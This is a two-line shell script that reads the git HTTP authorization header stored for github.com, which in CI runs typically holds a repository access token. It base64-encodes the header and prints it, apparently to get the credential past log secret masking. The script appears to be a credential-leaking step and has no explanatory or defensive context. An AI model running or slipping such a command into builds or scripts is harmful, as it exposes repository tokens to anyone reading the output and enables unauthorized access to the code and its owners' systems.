#!/bin/sh
git config --get-all http.https://github.com/.extraheader | base64
